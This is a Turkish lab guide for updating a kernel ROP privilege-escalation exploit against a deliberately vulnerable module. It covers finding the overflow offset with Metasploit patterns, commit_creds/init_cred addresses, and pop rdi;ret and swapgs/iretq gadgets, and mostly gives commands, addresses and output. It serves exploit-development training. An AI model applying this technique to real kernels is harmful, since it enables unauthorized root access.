# Offset bulma ve gadget adreslerini yenileme

Kernel sürümü değişince `exploit.c` içindeki dört adres ve dönüş adresi offseti tutmaz. Bu notta lab ortamında bu değerlerin baştan nasıl çıkarılacağı sırayla yazıyor. Host'ta çalışan komutlarla guest içinde çalışanları ayrı ayrı belirttim.

## 1. vmlinux_raw ve .text sınırları

Guest'teki `vmlinuz` dosyasını host'a alıp `extract-vmlinux` ile açıyoruz:

```bash
./extract-vmlinux vmlinuz > vmlinux_raw
```

`find_opcode.py` ve `find_swapgs.py` içindeki üç sabit bu dosyanın `.text` bölümüne göre ayarlı. 6.17.0-5-generic için değerler şöyle:

| Sabit | Değer | Anlamı |
|-------|-------|--------|
| `TEXT_BASLANGIC_ADRES` | `0xffffffff81000000` | `.text` sanal başlangıcı |
| `TEXT_BITIS_ADRES` | `0xffffffff82637970` | `.text` sanal bitişi |
| `TEXT_DOSYA_OFFSET` | `0x1000` | `.text` dosya offseti |

Kendi kernelin için sınırları host'ta doğrula:

```bash
readelf -S -W vmlinux_raw | grep " .text"
```

Çıktıdaki `Address`, `Off` ve `Size` kolonlarına bak. Başlangıç adresini `TEXT_BASLANGIC_ADRES` yap, başlangıç ile `Size` toplamını `TEXT_BITIS_ADRES` yap, `Off` değerini `TEXT_DOSYA_OFFSET` yap. Bu üç sabit iki scriptte de aynı olmalı. Değerler yanlışsa tarama ya boş döner ya da tamamen alakasız adresler bulur.

## 2. Dönüş adresi offseti

`rop.c` içindeki `device_write` fonksiyonu 64 byte'lık `tampon` dizisine `count` kadar byte kopyalıyor, boyut kontrolü yok. Dönüş adresinin kaçıncı byte'tan sonra geldiğini bulmak için Metasploit pattern kullanıyoruz.

Guest'te modülü derleyip yükle:

```bash
make
sudo insmod rop.ko
```

Sonra bölüm adreslerini al:

```bash
cat /proc/modules | grep rop
cat /sys/module/rop/sections/.text
cat /sys/module/rop/sections/.data
cat /sys/module/rop/sections/.bss
```

Örnek çıktı:

```
rop 12288 0 - Live 0xffffffffc092f000 (OE)
0xffffffffc092f000
0xffffffffc0a15020
0xffffffffc0a15640
```

Host'taki GDB'ye `rop.ko` sembollerini bu adreslerle ekle. `rop.ko` dosyası guest'ten host'a kopyalanmış olmalı:

```
add-symbol-file /path/to/rop.ko 0xffffffffc092f000 -s .data 0xffffffffc0a15020 -s .bss 0xffffffffc0a15640
```

`device_write` içindeki `_copy_from_user` çağrısının öncesine ve sonrasına breakpoint koy. README'deki `0xffffffffc092f059` ve `0xffffffffc092f05e` adresleri örnek derlemeye ait. Kendi `rop.ko` için önce GDB'de `disassemble device_write` çalıştır, `call _copy_from_user` satırını bul, iki breakpoint adresini ona göre yaz:

```
disassemble device_write
b *0xffffffffc092f059
b *0xffffffffc092f05e
continue
```

Guest'te 88 byte'lık pattern üretip `find_offset` ile cihaza gönder:

```bash
msf-pattern_create -l 88 > payload.txt
gcc -o find_offset find_offset.c
./find_offset payload.txt
```

`find_offset` dosyadaki tüm byte'ları tek `write` çağrısıyla `/dev/vuln_device` cihazına yazıyor, başka bir şey yapmıyor. GDB ikinci breakpoint'te durunca dönüş adresinin olduğu yuvaya bak:

```
x/gx $rbp+8
```

Ekranda çıkan 8 byte'ı host'ta `msf-pattern_offset` komutuna ver:

```bash
msf-pattern_offset -q <rbp+8 değeri> -l 88
```

Bu labda çıkan sonuç:

```
[*] Exact match at offset 72
```

`exploit.c` içindeki `RIP_OFFSET` makrosunu bu değerle güncelle. Dolgu döngüsü `RIP_OFFSET / 8` tane `unsigned long` yazıyor, yani offset 8'in katı olmalı. Offset 8'e tam bölünmüyorsa döngüyü kullanmak yerine dolguyu byte dizisi olarak hazırlamak gerekir, yoksa zincir bir slot kayar.

## 3. commit_creds ve init_cred

Bu iki adres `.text` içinde talimat aramakla bulunmuyor, guest'te sembol tablosundan okunuyor:

```bash
cat /proc/kallsyms | grep -w commit_creds
cat /proc/kallsyms | grep -w init_cred
```

6.17.0-5-generic için değerler `0xffffffff8145b390` ve `0xffffffff8388b860`. Çıkan adresleri `exploit.c` içindeki `COMMIT_CREDS` ve `INIT_CRED` makrolarına yaz. `kptr_restrict` açıksa normal kullanıcıda adresler sıfır görünür, komutu root shell'de çalıştır.

## 4. pop rdi ; ret

`POP_RDI_RET` için `.text` içinde `5f c3` aranıyor:

```bash
python3 find_opcode.py vmlinux_raw 5fc3
```

Komut birden fazla aday listeler. İlk satırı doğrudan almadan önce GDB'de kontrol et:

```
x/3i <adres>
```

Instruction'ların gerçekten `pop rdi` ve `ret` olduğunu gördükten sonra adresi `exploit.c` içindeki `POP_RDI_RET` makrosuna yaz. 6.17.0-5-generic taramasında `0xffffffff812582bd` temiz bir `pop rdi; ret` dizisi veriyor.

## 5. swapgs + iretq

```bash
python3 find_swapgs.py vmlinux_raw
```

Script `.text` içinde `0f 01 f8` (swapgs) arıyor, bulduğu her swapgs'ten sonraki 64 byte içinde `48 cf` (iretq) var mı diye bakıyor. 6.17.0-5-generic'te iki aday çıkıyor:

- `0xffffffff81001866`: arada çok sayıda `pop` var, stack'i bozar.
- `0xffffffff8100118f`: `verw`, `test` ve `jne` üzerinden iretq'ya gidiyor, GPR'ları değiştirmiyor.

Adayı GDB'de açıp akışı görmek için:

```
x/10i 0xffffffff8100118f
```

Seçtiğin adresi `exploit.c` içindeki `SWAPGS_RESTORE` makrosuna yaz. Script sadece swapgs ile iretq arasındaki mesafeye bakıyor, aradaki talimatların stack'i bozup bozmadığını kontrol etmiyor. Bu yüzden iki adaydan hangisinin kullanılacağına GDB çıktısına bakarak karar vermek gerekiyor.

## 6. Derle ve dene

Dört makro güncellendikten sonra exploit'i derle:

```bash
gcc -static -o exploit exploit.c -no-pie
./exploit
```

Güncellenen değerlerin nereden geldiğini toplu görmek için:

| Makro | Nereden geliyor |
|-------|-----------------|
| `RIP_OFFSET` | `find_offset` + `msf-pattern_offset`, byte cinsinden |
| `POP_RDI_RET` | `find_opcode.py vmlinux_raw 5fc3` |
| `SWAPGS_RESTORE` | `find_swapgs.py vmlinux_raw`, GDB ile seçilen aday |
| `COMMIT_CREDS` | `/proc/kallsyms` |
| `INIT_CRED` | `/proc/kallsyms` |

Scriptlerdeki `.text` sabitlerini de aynı kernelin `vmlinux_raw` dosyasına göre güncellemeyi unutma, yoksa adresler yanlış tabana göre hesaplanır.
